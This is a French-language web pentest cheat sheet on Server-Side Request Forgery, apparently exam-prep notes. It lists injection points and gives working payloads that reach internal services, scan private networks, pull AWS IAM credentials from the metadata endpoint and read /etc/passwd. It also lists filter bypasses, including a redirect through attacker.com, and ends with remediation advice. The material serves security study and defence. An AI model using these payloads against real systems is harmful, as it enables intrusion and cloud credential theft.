---
technique: "Server-Side Request Forgery (SSRF)"
os: Web
categorie: SSRF
tags: [web, ssrf, server-side, cloud]
---

> [[HOME]] · [[00-Methodologie-Web-Pentest]]

# Server-Side Request Forgery (SSRF)

Principe : l'appli récupère une **ressource à partir d'une URL fournie par l'utilisateur**. On la détourne pour que **le serveur** fasse des requêtes à sa place — vers son réseau interne, des services locaux, ou des métadonnées cloud.

---

## 1. Où le chercher
Tout endroit où l'appli va chercher une URL/ressource :
```
?url=http://...        ?image=http://...      ?webhook=...
import depuis URL, génération de PDF, preview de lien, proxy, uploads "par URL"
```

---

## 2. Exploitation
**Accéder à des services internes** (non exposés depuis l'extérieur) :
```
?url=http://127.0.0.1:80/
?url=http://127.0.0.1:8080/admin      (panel interne)
?url=http://localhost:6379/            (Redis, etc.)
```
**Scanner le réseau interne** (via les différences de réponse/temps) :
```
?url=http://192.168.0.1/   ... 192.168.0.254/
```
**Métadonnées cloud** (le jackpot en environnement cloud) :
```
# AWS
?url=http://169.254.169.254/latest/meta-data/
?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/
```

---

## 3. Contournements de filtres
```
http://127.0.0.1        →  http://localhost
                        →  http://0.0.0.0
                        →  http://[::1]
                        →  http://2130706433        (127.0.0.1 en décimal)
                        →  http://127.1
# Redirections / wrappers
?url=http://attacker.com/redirect→127.0.0.1
?url=file:///etc/passwd              (parfois le wrapper file:// passe)
?url=gopher://...                     (SSRF avancée : forger des requêtes brutes)
```

---

## Note pour un examen
La SSRF est moins fréquente que SQLi/upload/LFI au niveau PT1, mais à connaître : elle permet d'**atteindre des services internes** (un admin panel en localhost → autre vuln → foothold) ou des **creds cloud**. Teste-la quand un paramètre prend une URL.

## Remédiation
- **Whitelist** stricte des domaines/IP autorisés, bloquer les IP privées et `169.254.169.254`.
- Désactiver les wrappers inutiles, ne pas suivre les redirections, couche réseau segmentée.
